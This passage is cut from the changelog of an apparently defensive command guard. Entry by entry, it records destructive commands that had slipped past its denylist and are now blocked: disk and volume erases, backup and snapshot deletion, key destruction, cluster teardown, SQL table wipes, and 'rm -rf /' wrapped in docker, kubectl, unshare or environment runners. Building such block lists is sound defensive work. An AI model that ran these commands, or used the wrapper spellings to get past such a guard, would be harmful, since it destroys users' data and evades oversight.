dropDatabase was gated: db.users.drop()
(getCollection and bracket spellings
included), an empty-filter deleteMany or
legacy remove, an empty-filter updateMany
or legacy update (every document
rewritten), and runCommand({drop: ...})
now trip infra_destroy, in the eval
string and on stdin. Scoped forms stay
allowed: a real filter, deleteOne and
updateOne, dropIndex and dropIndexes
(rebuildable), countDocuments, find, and
runCommand ping.

- Corpus: 1581/1581 attacks blocked
  (12 new), 0/1521 benign controls
  blocked (12 new).

## 0.21.206 - 2026-12-21

Alternate spellings of the whole-table
wipe were allowed: DROP OWNED BY drops
every object a role owns in the current
database and now trips sql_drop, and the
MySQL multi-table form (DELETE t FROM t,
DELETE t, u FROM t JOIN u) with no WHERE,
a WHERE true / 1=1, or a bare WHERE 1
now trips sql_wipe, as does a plain
DELETE FROM with WHERE 1. Scoped forms
stay allowed: REASSIGN OWNED BY, one
role/index/view drop, a multi-table
delete with a real predicate, and a
LIMIT-capped delete, which caps how many
rows it can take even with no WHERE.
One scoped release delete (gh release
delete, --cleanup-tag included) also
stays allowed.

- Corpus: 1569/1569 attacks blocked
  (12 new), 0/1509 benign controls
  blocked (12 new).

## 0.21.205 - 2026-12-21

Whole-table wipes that keep the schema
were allowed while DROP was gated:
TRUNCATE [TABLE] and DELETE FROM with no
WHERE now trip sql_wipe across the SQL
clients and on stdin, as does a WHERE
true / 1=1 with nothing after it, the
same wipe spelled scoped. SQLite has no
TRUNCATE, so its unscoped DELETE is the
form that matters there. Scoped forms
stay allowed: a DELETE with a real
predicate (including 1=1 AND a real
condition), the TRUNCATE(x, d) numeric
function, updates, and reads.

- Corpus: 1557/1557 attacks blocked
  (12 new), 0/1497 benign controls
  blocked (12 new).

## 0.21.204 - 2026-12-21

Neo4j and Cassandra teardown was allowed
while the other database shells were
gated: cypher-shell DROP DATABASE, CREATE
OR REPLACE DATABASE (drop plus create
upstream, composite form included), and
an unfiltered MATCH ... DETACH DELETE now
trip infra_destroy, as do nodetool
decommission, removenode with a node id
or -force, assassinate, and clearsnapshot
with no -t tag (every snapshot on the
node). Scoped forms stay allowed: a
property map or WHERE on the delete, DROP
INDEX (rebuildable), one named snapshot,
removenode status, repair, and reads.
nodetool truncate is not a real command
(truncatehints is the hint form), so it
was not padded.

- Corpus: 1545/1545 attacks blocked
  (12 new), 0/1485 benign controls
  blocked (12 new).

## 0.21.203 - 2026-12-21

DROP statements through the alternate
SQL clients were allowed while psql and
mysql were gated: mysqlsh, mycli, pgcli,
usql, trino, presto, spark-sql, hive,
beeline, and impala-shell now judge the
same drop pattern. arangosh joins
mongosh as a JS-eval shell whose
_dropDatabase, collection _drop, and
truncate forms trip infra_destroy.
Selects and arangosh reads (count,
_collections) stay allowed. Routine
backup retention (wal-g retain/before
with --confirm, pgbackrest expire) and
litestream reset (local state only)
were probed and stay allowed.

- Corpus: 1533/1533 attacks blocked
  (12 new), 0/1473 benign controls
  blocked (12 new).

## 0.21.202 - 2026-12-21

Alternate spellings of teardown already
gated under its first name were allowed:
the lvm multi-call wrapper in front of
lvremove/vgremove/pvremove, etcdctl del
--from-key (the unbounded range delete,
like the --prefix form), the nix
generation wipes behind
nix-collect-garbage -d (nix-env
--delete-generations old, bare nix
profile wipe-history, nix-store --gc
--delete-old), and hcloud image delete
(the Hetzner snapshot/backup image).
Scoped forms stay allowed: lvm reads,
one etcd key, numbered generations, an
--older-than retention window, dry
runs, and image listing.

- Corpus: 1521/1521 attacks blocked
  (12 new), 0/1461 benign controls
  blocked (12 new).

## 0.21.201 - 2026-12-21

Managed-datastore deletion through the
alternate clients was allowed while the
provider-CLI counterparts were gated:
firebase firestore:databases:delete,
hosting:sites:delete, and
database:remove at the root path,
upstash redis/vector/search/team
delete, avn service terminate, render
pg/kv delete with --confirm, and
neonctl databases delete. Preview and
scoped forms stay allowed: Render
pg/kv delete without --confirm only
previews, Upstash delete --dry-run,
avn power-off, one Realtime Database
path, one Upstash backup, and
preview-branch cleanup on Neon and
PlanetScale.

- Corpus: 1509/1509 attacks blocked
  (12 new), 0/1449 benign controls
  blocked (12 new).

## 0.21.200 - 2026-12-21

Windows whole-volume erase and recovery
destruction were allowed, the
counterparts of the mkfs and diskutil
forms already gated: format over a drive
letter, the Storage cmdlets
Format-Volume, Clear-Disk, and
Remove-Partition, cipher /w and
manage-bde -wipefreespace free-space
overwrites, and the recovery layer:
vssadmin and wmic shadow-copy deletion,
wbadmin backup and catalog deletion or
disable, bcdedit entry deletion and
recovery-disable settings, reagentc
/disable, and dism /resetbase. Names
match case-insensitively with .exe/.com
suffixes and glued drive-letter paths,
and cmd /c plus powershell/pwsh
-Command strings are now judged as
commands in their own right, like
bash -c. Scoped forms stay allowed:
list/get/enum/info reads, creating a
shadow copy or a backup, deleting one
named or oldest shadow copy, cipher
encryption, Initialize-Disk on a raw
disk, New-Partition,
Remove-PartitionAccessPath, and the
Format-Table display cmdlet.

- Corpus: 1497/1497 attacks blocked
  (27 new), 0/1437 benign controls
  blocked (26 new).

## 0.21.199 - 2026-12-21

macOS whole-device erase was allowed:
diskutil eraseDisk/eraseVolume write a
fresh empty filesystem, partitionDisk
and mergePartitions rewrite the
partition map over existing volumes,
reformat erases in place,
secureErase/zeroDisk/randomDisk
overwrite the media, and the apfs
deleteContainer/deleteVolume/
deleteVolumeGroup/eraseVolume verbs
destroy the container or volume with
its data (createContainer erases a
partition into an empty container).
Verbs match case-insensitively, `ap`
aliases `apfs`, and a leading `quiet`
word no longer hides the verb. The
newfs/newfs_* formatters (the macOS
mkfs counterparts) and asr restore
--erase now trip as well. Scoped forms
stay allowed: diskutil list/info/
verify reads, mount/unmount/eject/
rename, one APFS snapshot delete,
addVolume, secureErase freespace (free
space only), and asr info.

- Corpus: 1470/1470 attacks blocked
  (19 new), 0/1411 benign controls
  (12 new).

## 0.21.198 - 2026-12-21

Whole-device erase was allowed: nvme
format and sanitize erase the namespace
or device, nvme delete-ns removes the
namespace itself, hdparm
--security-erase and
--security-erase-enhanced are the ATA
secure erase, and vmrun deleteVM
deletes the VM and its disks. All now
trip infra_destroy, with vmrun global
flags (-T/-h/-P/-u/-p/-gu/-gp) stripped
so they cannot hide the subcommand.
Scoped forms stay allowed: nvme
list/id-ctrl/smart-log, hdparm -I/-t,
vmrun list/stop, and virsh destroy,
which only powers the guest off. oras
repo delete does not exist (repo
ls/tags only), so nothing was added
for it.

- Corpus: 1451/1451 attacks blocked
  (8 new), 0/1399 benign controls
  (8 new).

## 0.21.197 - 2026-12-21

Postgres backup and cluster deletion
was allowed: pgbackrest stanza-delete
permanently removes every backup and
WAL archive for a stanza, barman
delete and barman-cloud-backup-delete
by backup id (or a zeroed retention
policy) remove backups and their WAL,
wal-g delete with --confirm removes
everything, a zero retain count, or
one target backup, and pg_dropcluster
removes a whole cluster with its data
directory. All now trip infra_destroy.
Previews and routine retention stay
allowed: wal-g delete without
--confirm, retain with a real count,
before <name>, barman-cloud --dry-run
and REDUNDANCY 3, pgbackrest
info/backup/expire, barman
list-backup/backup, pg_lsclusters.

- Corpus: 1443/1443 attacks blocked
  (12 new), 0/1391 benign controls
  (13 new).

## 0.21.196 - 2026-12-21

Turning off Borg append-only mode
was allowed: `borg config REPO
append_only 0` is the documented off
switch for the repository's
immutability guard, and --delete
removes the key entirely, so the
next prune or delete permanently
removes data the guard was holding.
Both now trip infra_destroy on borg
and borg2. Turning it on, reading
it, listing config, other keys, and
--cache edits stay allowed.

- Corpus: 1431/1431 attacks blocked
  (6 new), 0/1378 benign controls
  (7 new).

## 0.21.195 - 2026-12-21

Borg debug object writes were
allowed: debug delete-obj deletes
repository objects without checking
whether they are in use, and put-obj
writes raw storage, neither updating
the chunk index or metadata. Both
now trip infra_destroy on borg and
borg2. Read-only debug forms, borg2
key remove (admin and last key are
protected), transfer (never deletes),
repo-compress, and compact
--threshold 0 stay allowed.

- Corpus: 1425/1425 attacks blocked
  (4 new), 0/1371 benign controls
  (7 new).

## 0.21.194 - 2026-12-21

Borg 2 was allowed: it ships as
borg2 (and as a borg binary speaking
the 2.x syntax), and judging only
the borg 1 head let borg2 prune,
delete, recreate with an exclude
filter, check --repair, and the new
repo-delete whole-repository form
through, plus remote-repository
create as egress. Both heads now
judge the same destructive forms.
Repo listing, dry-run prune,
recompress recreate, plain check,
compact, and rename stay allowed.

- Corpus: 1421/1421 attacks blocked
  (9 new), 0/1364 benign controls
  (7 new).

## 0.21.193 - 2026-12-21

Borg with-lock was allowed: it runs
an arbitrary command with the
repository lock held, and judging
borg alone let every wrapped command
through, denylist and egress alike.
Both spellings now judge the inner
command: borg 1 `with-lock REPO cmd`
and borg2 `with-lock cmd` with the
repository from -r/--repo or
BORG_REPO. The documented rsync copy
under the lock and borg list stay
allowed.

- Corpus: 1412/1412 attacks blocked
  (8 new), 0/1357 benign controls
  (5 new).

## 0.21.192 - 2026-12-21

Borg upgrade --inplace was allowed:
plain upgrade first makes a hardlink
backup copy of the repository, but
--inplace (older -i) rewrites it with
no way back, and upstream warns it
can permanently damage the
repository. Plain upgrade, dry runs,
key import (scoped credential
restore), duplicity cleanup --force
(only extraneous files, complete
sets preserved), duplicati
compact/vacuum, and restic
rebuild-index stay allowed.

- Corpus: 1404/1404 attacks blocked
  (3 new), 0/1352 benign controls
  (8 new).

## 0.21.191 - 2026-12-21

Backup repair forms were allowed:
attic check --repair and attic prune
(borg prune under its older name),
duplicati repair (aligns database and
remote storage, deleting remote files
the database does not know) and
purge-broken-files (removes every
unrestorable file, including parts
that could still restore), and kopia
snapshot fix invalid-files/remove-files
with --commit, which rewrites snapshot
manifests. Previews without --commit,
list-broken-files, dry runs, passphrase
changes (credential rotation), and
kopia maintenance set --owner stay
allowed.

- Corpus: 1401/1401 attacks blocked
  (7 new), 0/1344 benign controls
  (10 new).

## 0.21.190 - 2026-12-21

Borg and borgmatic check --repair
were allowed: check is read-only by
default, but repair mode is lossy by
design. Upstream warns it might remove
whole archives from the manifest,
replace corrupt or lost chunks with
zeroes, and delete orphaned chunks,
and recommends backing up the
repository first. Plain check,
--verify-data, duplicacy check
-fossils (read-only), restic check
--read-data, restic migrate
upgrade_repo_v2 (one-way format bump,
data preserved), borg rename, and
kopia snapshot pin --remove stay
allowed.

- Corpus: 1394/1394 attacks blocked
  (4 new), 0/1334 benign controls
  (8 new).

## 0.21.189 - 2026-12-21

Restic snapshot repair/rewrite with
--forget and filtered Borg recreate
were allowed: repair snapshots and
rewrite only add modified snapshots by
default, but --forget removes the
originals after creating replacements,
and upstream warns repairing and
deleting broken snapshots causes data
loss. Borg recreate replaces archives
in place, so an exclude or pattern
filter permanently deletes the filtered
files from every recreated archive.
The no-forget and dry-run forms, plain
recreate, recreate --target (original
kept), compact, repair index, key
remove (cannot remove the key in use),
and kopia policy delete (resets to
defaults) stay allowed.

- Corpus: 1390/1390 attacks blocked
  (8 new), 0/1326 benign controls
  (11 new).

## 0.21.188 - 2026-12-21

Velero location deletion and Kopia
repository-storage destruction were
allowed: deleting a backup or snapshot
location removes the only pointer
Velero has to the bucket or snapshot
provider, so no future backup lands
there and nothing restores from it
until the location is recreated, like
schedule delete. Kopia blob delete,
blob gc, and content delete are hidden
commands upstream gates behind
dangerous-commands because they
destroy repository storage below the
snapshot layer, and maintenance with
--safety=none disables every GC safety
margin, which upstream warns can
delete live blobs and corrupt the
repository. Restore delete (record and
log files only), plain and --full
maintenance, blob/content reads,
repository disconnect, and lock
removal stay allowed.

- Corpus: 1382/1382 attacks blocked
  (8 new), 0/1315 benign controls
  (11 new).

## 0.21.187 - 2026-12-21

Velero uninstall and zeroed Kopia
retention were allowed: velero
uninstall removes the namespace, CRDs,
and RBAC, every Backup and Schedule
record with them, like istioctl
uninstall; the objects in the bucket
survive but nothing is left that can
restore them. Kopia retention is the
union of the six keep-* counts, so a
policy set zeroing all six leaves no
rule that claims any snapshot and the
next snapshot run expires the whole
history, like borg prune --keep-daily
0. Zeroing one count (the common
--keep-hourly 0 tuning), a sane full
policy, policy show, and velero
version stay allowed.

- Corpus: 1374/1374 attacks blocked
  (4 new), 0/1304 benign controls
  (6 new).

## 0.21.186 - 2026-12-21

Confirmed Kopia snapshot deletion and
Velero schedule deletion were allowed:
kopia snapshot delete <id> --delete
(including --all-snapshots-for-source)
and kopia snapshot expire --delete
remove snapshot manifests, like borg
delete; the previous rule only matched
a --all form Kopia does not have.
velero schedule delete stops every
future backup the schedule would have
made, like aws backup
delete-backup-plan. Kopia previews
without --delete, --delete=false,
snapshot create/list, and velero
schedule get/describe/pause stay
allowed.

- Corpus: 1370/1370 attacks blocked
  (5 net new, 1 form corrected),
  0/1298 benign controls (7 new).

## 0.21.185 - 2026-12-21

Key destruction on the other clouds
was allowed: oci kms management key,
key-version, and vault schedule-deletion
(the vault form takes every key in it),
oci vault secret-version
schedule-deletion, ibmcloud kp key and
keystore delete, hpcs uko
managed-key-delete, tke
cryptounit-zeroize, scw keymanager key
delete and delete-key-material, and
vault delete transit/keys/<name> make
everything encrypted under the key
unrecoverable, like the AWS, GCP, and
Azure key forms already covered.
Reversible lifecycle forms stay allowed:
cancel-deletion, disable, restore,
rotation, and reads.

- Corpus: 1365/1365 attacks blocked
  (11 new), 0/1291 benign controls
  (11 new).

## 0.21.184 - 2026-12-21

Node-pool deletion was allowed:
eksctl delete nodegroup, aws eks
delete-nodegroup, gcloud container
node-pools delete, az aks nodepool
delete, doctl kubernetes cluster
node-pool delete, scw k8s pool delete,
linode-cli lke pool-delete, vultr-cli
kubernetes node-pool delete, ibmcloud
ks/oc worker-pool rm, oci ce node-pool
delete, and kops delete instancegroup
--yes drain and terminate every node
in the pool, evict its workloads, and
lose node-local data with no undo on
the far side, like the whole-cluster
deletes already covered. Scoped forms
stay allowed: get/describe/show reads,
scaling a pool to zero (the pool
definition survives and can scale
back), a kops instancegroup delete
without --yes (preview only), and
openshift-install destroy bootstrap
(the temporary bootstrap node, removed
as a normal install step).

- Corpus: 1354/1354 attacks blocked
  (14 new), 0/1280 benign controls
  (16 new).

## 0.21.183 - 2026-12-21

Identity-store destruction was
allowed: etcdctl user delete, role
delete, and auth disable (auth off
cluster-wide), Consul and Nomad ACL
policy, role, auth-method, and
binding-rule delete, and vault policy
delete remove the principal, policy,
or login path itself with no undo on
the far side, like the IAM deletes
already covered. Scoped forms stay
allowed: deleting or revoking one
token is credential rotation,
removing one etcd member leaves the
cluster standing, and list, read, and
write forms are ordinary
administration. Global value flags
added for etcdctl, consul, and nomad
so they cannot hide the subcommand.

- Corpus: 1340/1340 attacks blocked
  (16 new), 0/1264 benign controls
  (16 new).

## 0.21.182 - 2026-12-21

Whole-cluster teardown was allowed:
kubeadm reset reverts the node and
removes its certs and stacked etcd
data, the k3s and rke2 uninstall
scripts remove the cluster and its
data directory, microk8s, k0s, and
k0sctl reset wipe cluster state,
openshift-install destroy cluster and
kops delete cluster --yes destroy the
cloud resources, linode-cli lke
cluster-delete deletes the managed
cluster, and kubectl/oc delete -f/-k
deletes every resource in the
manifest or kustomization, which is
also how a linkerd uninstall pipe
takes the mesh out. Scoped forms stay
allowed: init, version, status, and
stop forms, a kops delete preview
without --yes, apply -f, a manifest
delete dry run, and one named
workload delete.

- Corpus: 1324/1324 attacks blocked
  (20 new), 0/1248 benign controls
  (20 new).

## 0.21.181 - 2026-12-21

Partition-table, pool-label, and
keyslot destruction was allowed:
sgdisk --zap-all/-Z and --clear/-o
wipe or empty the GPT and --delete/-d
removes a partition, sfdisk --delete
removes one partition or every one
when no number is given, parted rm
removes a partition and mklabel writes
a fresh label over the old table,
zpool labelclear clears the pool label
off a device, cryptsetup luksRemoveKey
and luksKillSlot destroy a LUKS
keyslot, fscrypt purge removes every
fscrypt protector and metadata record
on the filesystem, and istioctl
uninstall removes the mesh control
plane, with --purge taking the CRDs
too. Scoped forms stay allowed:
print/list/dump/status reads, a GPT
backup, adding a LUKS key, importing a
pool, a labelclear dry run, an
istioctl uninstall dry run, and
linkerd uninstall, which only prints
manifests and deletes nothing on its
own.

- Corpus: 1304/1304 attacks blocked
  (18 new), 0/1228 benign controls
  (18 new).

## 0.21.180 - 2026-12-21

Certificate, DNS-zone, and
trust-store destruction was allowed:
acme.sh --remove and --revoke delete
or revoke the cert like certbot
delete, step ca certificate revoke
revokes it at the CA, vault lease
revoke -prefix mass-revokes every
lease under the prefix, etcdctl
snapshot restore overwrites the
cluster data directory, knotc
zone-purge, pdnsutil delete-zone,
and rndc delzone delete the zone,
iptables-restore and nft -f replace
the whole ruleset from a file,
semanage fcontext -D deletes every
local file-context customization,
veritysetup and integritysetup
format overwrite the device
metadata, tpm2_clear destroys TPM
ownership and every sealed key,
sbctl remove-keys and mokutil
--reset wipe the secure boot key
stores, and flashrom -w/-E writes or
erases the firmware itself. Scoped
forms stay allowed: list and status
reads, renewing a cert, revoking one
lease, saving or checking a
snapshot, flushing a zone journal to
its file, a noflush or test firewall
load, an nft check-only load,
reading firmware back, DNS cache
flushes, and ip route del default,
one scoped reversible route.

- Corpus: 1286/1286 attacks blocked
  (21 new), 0/1210 benign controls
  (24 new).

## 0.21.179 - 2026-12-21

Firewall and host-state teardown
remnants were allowed: nft delete
ruleset drops every table at once,
ipset destroy and flush empty every
set or the named set whole,
conntrack -F flushes the whole
connection table, iptables -X
deletes user chains, iw dev del
removes the wireless interface,
nmcli connection delete removes the
saved profile with its credentials
and device delete the virtual
device, xe vm-destroy and
vm-uninstall delete the XenServer VM
and its disks, snap remove --purge
deletes the data snapshot a plain
remove keeps for restore, and
tmpwatch or tmpreaper at zero age is
a whole-directory delete. Scoped
forms stay allowed: list and show
reads, deleting one ipset entry or
one firewall rule, a scoped
conntrack delete, snap remove
without --purge, tmpwatch at a real
age or in test mode, and cache
purges, which only remove
rebuildable objects.

- Corpus: 1265/1265 attacks blocked
  (24 new), 0/1186 benign controls
  (23 new).

## 0.21.178 - 2026-12-21

Whole-scope network, storage, and
instance teardown was allowed: ip
netns delete (every namespace with
-all) and ip xfrm state/policy flush,
bridge fdb flush, and tc qdisc del
root drop the networking state
wholesale, losetup -D, dmsetup
remove_all, and mdadm --stop --scan
detach every loop device, device-
mapper device, or RAID array at once,
zpool destroy deletes the pool and
every dataset in it, flatpak uninstall
--all removes every app, nix-collect-
garbage -d and guix gc --delete-
generations delete the rollback
generations along with the garbage,
and lxc/incus delete removes the
instance and its disk. Scoped forms
stay allowed: list/show forms,
detaching one loop device, removing
one dm device, stopping one array,
zpool export (import brings it back),
one flatpak app, plain garbage
collection without generation
deletion, terminating one named
machine (power only), locking sessions
(reversible), and systemctl kill on
one unit.

- Corpus: 1241/1241 attacks blocked
  (18 new), 0/1163 benign controls
  (22 new).

## 0.21.177 - 2026-12-21

Whole-host and whole-user
teardown on the local box was
allowed: ip flush drops every
address, route, neighbour, or
rule in scope and ip link delete
removes the interface itself,
umount -a and swapoff -a detach
every mount and swap area,
journalctl --vacuum-time,
--vacuum-size, and --vacuum-files
delete archived journal history
down to the bound, recursive wipe
and srm secure-delete a whole
tree, kubectl drain with
--delete-emptydir-data destroys
pod-local data across a node,
loginctl terminate-user, kill-user,
and terminate-seat end every
session in scope, pkill -u and
killall -u signal every process a
user owns, and an lftp mirror
--delete arriving on stdin ran
unseen. Scoped forms stay allowed:
show forms and deleting one
address, one mount or swap area,
journal reads and --rotate
(history survives), one
secure-deleted file, a plain drain
(emptyDir pods block it),
terminating one session, and
signalling processes by one name.

- Corpus: 1223/1223 attacks blocked
  (23 new), 0/1141 benign controls
  (23 new).

## 0.21.176 - 2026-12-21

Whole-schedule, whole-firewall,
and whole-home deletion on the
local host was allowed: crontab
-r removes a user's entire
schedule with no backup,
iptables/ip6tables flush, nft
flush/delete table, and ufw reset
drop every rule in scope at once,
userdel -r and deluser
--remove-home take the home
directory with the account, kill
with target -1 signals every
process the caller may kill, and
unison -force and lftp mirror
--delete make one side match the
other by deleting the difference.
Scoped forms stay allowed:
listing or editing a crontab,
deleting one firewall rule, ufw
disable (rules survive), removing
an account without its home,
signalling one pid (kill -1 <pid>
is SIGHUP, signal 0 only probes),
and plain unison or lftp mirror
without the delete option.

- Corpus: 1200/1200 attacks blocked
  (20 new), 0/1118 benign controls
  (20 new).

## 0.21.175 - 2026-12-21

Mirror sync with delete semantics
was allowed: rsync --delete (and
--delete-delay/--delete-excluded,
--remove-source-files), rclone
sync/move, aws s3 sync --delete
and s3 mv --recursive, gsutil
rsync -d, gcloud storage rsync
--delete-unmatched-destination-
objects, azcopy sync
--delete-destination=true, s3cmd
sync --delete-removed, mc mirror
--remove, and b2 sync --delete all
delete whatever the source does
not have, so an empty or wrong
source empties the destination.
Compose down -v/--volumes
(docker/podman/nerdctl and
docker-compose) deletes the named
volumes the stack declares, and
zfs receive -F force-rolls the
target dataset back, destroying
newer snapshots. Plain copy/sync
without the delete option, dry
runs, rsync --max-delete 0, plain
compose down, plain zfs receive,
terraform state rm, and kubectl
delete of one deployment stay
allowed.

- Corpus: 1180/1180 attacks blocked
  (21 new), 0/1098 benign controls
  (21 new).

## 0.21.174 - 2026-12-21

Backup wrappers, snapshot pruning,
and whole-store deletion through
alternate clients were allowed:
borgmatic prune/delete drive borg
from a config file, sanoid
--prune-snapshots/--force-prune/
--cron purge expired ZFS snapshots,
syncoid --delete-target-snapshots
and --force-delete destroy target
snapshots or the target dataset,
attic delete and duplicati
delete/purge drop backup history,
restic forget with a --keep-*
retention policy deletes snapshots
even without --prune, azcopy
remove --recursive empties a
container, garage bucket delete
removes the bucket, finch vm
remove deletes the VM disk, finch
volume rm/prune match docker, and
zfs rollback -r/-R destroys every
newer snapshot. Dry runs, sanoid
--readonly, one named object or
snapshot, plain rollback/restore
to one snapshot, listing, and
creating stay allowed.

- Corpus: 1159/1159 attacks blocked
  (19 new), 0/1077 benign controls
  (17 new).

## 0.21.173 - 2026-12-21

Backup-retention pruning and mass
snapshot deletion were allowed:
btrbk prune (and --wipe, all but
the latest), backintime
remove/smart-remove, and duplicacy
prune delete the backup history
itself, the same shape as borg
prune. A zfs snapshot range
(@first%last), comma list, or
-r/-R recursive destroy is mass
snapshot deletion, and finch
system prune cleans unused
volumes by default. Dry runs,
btrbk clean, one named zfs
snapshot, listing, and image-only
prune stay allowed.

- Corpus: 1140/1140 attacks blocked
  (14 new), 0/1060 benign controls
  (11 new).

## 0.21.172 - 2026-12-21

Snapshot deletion and
remove-all-containers were allowed:
timeshift --delete/--delete-all and
snapper delete (one snapshot or a
range) remove the rollback points
themselves, and tarsnap --delete/-d
removes a stored archive, the same
shape as borg delete. Removing every
container at once (podman/buildah
rm --all, crictl rm/rmp --all on the
node runtime) takes each writable
layer with it. Listing or creating
snapshots and archives, one named
container, and listing with -a stay
allowed.

- Corpus: 1126/1126 attacks blocked
  (12 new), 0/1049 benign controls
  (11 new).

## 0.21.171 - 2026-12-21

Whole-store container and
backup-history deletion was allowed:
nerdctl volume prune/rm and system
prune --volumes (docker/podman forms
were covered, nerdctl was not),
podman system reset (every pod,
container, image, network, volume,
and the storage directories), and
podman/buildah rmi --all including
locally built, unpushed images.
Backup-history deletion through the
older tools was allowed too:
duplicity remove-older-than and
remove-all-but-n-full with --force
(without --force duplicity only
lists, and that stays allowed), and
rdiff-backup remove increments.
Image/container prune without
volumes stays allowed, like docker
system prune -f: unused, rebuildable
objects only, never volume data.

- Corpus: 1114/1114 attacks blocked
  (13 new), 0/1038 benign controls
  (12 new).

## 0.21.170 - 2026-12-21

Registry-side image deletion through
the daemonless OCI clients was
allowed: crane delete, skopeo
delete, oras manifest/blob delete,
regctl tag rm and manifest/blob
delete, and apptainer delete. The
database-admin remnants were allowed
too: influx delete with no predicate
(every series in the range) and
influx org delete, promtool tsdb
delete, dropuser next to the dropdb
already covered, cqlsh DROP
KEYSPACE/TABLE (cqlsh was not a
named SQL client and keyspace was
not a named drop kind), and
neo4j-admin database drop. Scoped
forms stay allowed: list/inspect/
tag/fetch reads, a predicate-scoped
influx delete, promtool analyze/
check, DROP INDEX, and neo4j-admin
info/dump.

- Corpus: 1101/1101 attacks blocked
  (19 new), 0/1026 benign controls
  (18 new).

## 0.21.169 - 2026-12-21

Whole-machine deletion on the local
hypervisors and VM managers was
allowed: virsh undefine, vol-delete,
and pool-delete; Proxmox qm/pct
destroy; VBoxManage unregistervm
--delete; prlctl, tart, limactl,
colima, and orb/orbctl delete (plus
orb reset); multipass delete/purge;
vagrant destroy; podman/docker
machine rm; and talosctl reset. The
IaC wrappers around terraform
destroy were allowed too: terragrunt
destroy, run-all destroy, and run
--all destroy, plus cdktf destroy.
OpenShift oc delete project (and the
namespace/pv/pvc/crd/--all kinds
kubectl already gated) was allowed,
as were pulsar-admin topics,
namespaces, tenants, and clusters
delete and rabbitmqadmin delete
queue/vhost. Scoped forms stay
allowed: stop/halt/shutdown and list
reads, virsh destroy (power-off
only), pool-destroy, one snapshot
delete, unregistervm without
--delete, terragrunt plan/apply,
cdktf deploy, one Pulsar subscription
delete, and one rabbitmqadmin
exchange delete.

- Corpus: 1082/1082 attacks blocked
  (35 new), 0/1008 benign controls
  (37 new).

## 0.21.168 - 2026-12-21

Remaining whole-resource deletion
spellings on clients already partly
covered were allowed: Fly postgres,
redis, mpg, storage, and machines
destroy; DigitalOcean doctl
kubernetes/k8s cluster delete;
Cloudflare wrangler delete (the
worker itself), pages project,
hyperdrive, vectorize, and workflows
delete; and JetStream nats stream
rm/purge, kv rm, and object/obj rm
of a whole bucket. Local storage
teardown below the volume-manager
forms was allowed too: btrfs
subvolume delete, pvremove,
cryptsetup luksErase/erase/
luksFormat, mdadm --zero-superblock,
rbd rm and snap purge, gluster
volume delete, and ceph osd pool
delete, fs rm, and osd purge.
Scoped forms stay allowed: list
reads, one wrangler secret or Pages
deployment, one NATS key, object,
or consumer, and one named RBD
snapshot.

- Corpus: 1047/1047 attacks blocked
  (29 new), 0/971 benign controls
  (24 new).

## 0.21.167 - 2026-12-21

Whole-resource deletion through the
second-tier cloud provider CLIs the
big-three table does not name was
allowed: Scaleway scw instance
server/volume, rdb instance, and k8s
cluster delete; Oracle oci compute
instance terminate, os bucket, db
autonomous-database, and bv volume
delete; IBM ibmcloud is instance-
delete, ks/oc cluster rm, cos bucket-
delete, and resource service-instance-
delete; Alibaba aliyun ecs
DeleteInstance, rds DeleteDBInstance,
and oss/ossutil rb plus recursive rm
(standalone ossutil too); and the
Linode/Vultr managed database
spellings (linode-cli databases
mysql/postgresql-delete, vultr-cli
database delete). Global
profile/region flags no longer hide
the subcommand for these clients.
Scoped forms stay allowed:
list/get/describe reads, one rdb
endpoint, one IBM service key, and a
single OSS object.

- Corpus: 1018/1018 attacks blocked
  (25 new), 0/947 benign controls
  (21 new).

## 0.21.166 - 2026-12-21

Whole-resource deletion through
the PaaS and data-plane clients
the provider-CLI table does not
name was allowed: supabase
projects delete, flyctl volumes
destroy, doctl databases delete,
wrangler r2 bucket / d1 / kv
namespace / queues delete, dokku
apps:destroy, koyeb apps/services
delete, surge teardown, modal
volume/secret delete, influx
bucket delete, etcdctl del
--prefix, consul kv delete
-recurse, and nomad volume delete
plus nomad job stop -purge.
Scoped forms stay allowed: list
and status reads, a single etcd
or consul key delete, and a plain
nomad job stop without -purge.

- Corpus: 993/993 attacks blocked
  (19 new), 0/926 benign controls
  (17 new).

## 0.21.165 - 2026-12-21

Whole-store and whole-project
deletion through the alternate
clients was allowed while the
provider-CLI spellings were gated:
rclone delete (empties the whole
path; deletefile stays allowed),
mc rm --recursive and mc rb
--force, b2 delete-bucket and
b2 rm --recursive, s3cmd
recursive rb/del, az storage blob
delete-batch, firebase
firestore:delete --all-collections,
vercel project/projects rm/remove
(the bare vercel rm deployment
form was already gated), railway
delete and project/volume/bucket/
environment delete, and render
services/service delete. Scoped
forms stay allowed: one object or
document, an empty-bucket remove
without force/recursive, one env
var, and read forms.

- Corpus: 974/974 attacks blocked
  (20 new), 0/909 benign controls
  (17 new).

## 0.21.164 - 2026-12-21

Namespace-entry wrapper flag tables
had holes verified against each tool's
own --help: unshare --setgroups/--
boottime/--monotonic/-R/-w/-S, nsenter
-W/--wdns, bwrap --args/--bind-
fd/--ro-bind-fd/--chmod/--userns-
block-fd, proot -i/--change-id, and
systemd-run -u/-H/--on-boot
family/--expand-environment all left
their value as a fake command head, so
the real command behind them was never
judged. Worse, optional-value options
were listed as value-taking, so
unshare --mount-proc rm -rf / and
nsenter -S rm -rf / ate the command
itself; those options only take a
value via =, and a separate token
after them is the program. Flag tables
corrected both ways; read forms
(unshare --mount-proc ls, nsenter -S
ls) stay allowed.

- Corpus: 954/954 attacks blocked
  (23 new), 0/892 benign controls
  (8 new).

## 0.21.163 - 2026-12-21

Container/VM boundary bypass,
the next form of the runner
miss: egress already unwrapped
`docker exec box curl ...`, but
the denylist keyed on the
boundary tool, so `docker exec
box rm -rf /`, `docker run -v
/:/host alpine rm -rf /host`,
`docker compose exec web rm -rf
/`, `kubectl exec pod -- rm -rf
/`, and the podman, nerdctl,
buildah, ctr, oc, lxc, incus,
multipass, vagrant, lima,
colima, minikube, and apptainer
forms bypassed every rule, and
`docker run`/`compose`/
`kubectl run` inner curl also
skipped egress. The boundary
tool, its verb, its flags, and
the target positional
(container, image, pod,
instance) are now stripped
during command normalization,
including the `docker run
--entrypoint rm alpine -rf /`
form where the entrypoint is
the command head, so the inner
command judges exactly like its
bare form. Read and scoped
forms keep their own rules:
`docker ps`, `docker volume
ls`, `kubectl get`, a bare
`docker run alpine` with no
literal command, and
`apptainer run` runscript
arguments stay allowed.

- Corpus: 931/931 attacks blocked
  (31 new), 0/884 benign controls
  (16 new).

## 0.21.162 - 2026-12-20

Environment/tool runner bypass,
same shape as the gcloud
release-track miss: the denylist
keyed on the first word, so
`uv run rm -rf /`, `conda run
-n base aws s3 rb ...`, `mise
exec -- curl ...`, and every
other managed-environment runner
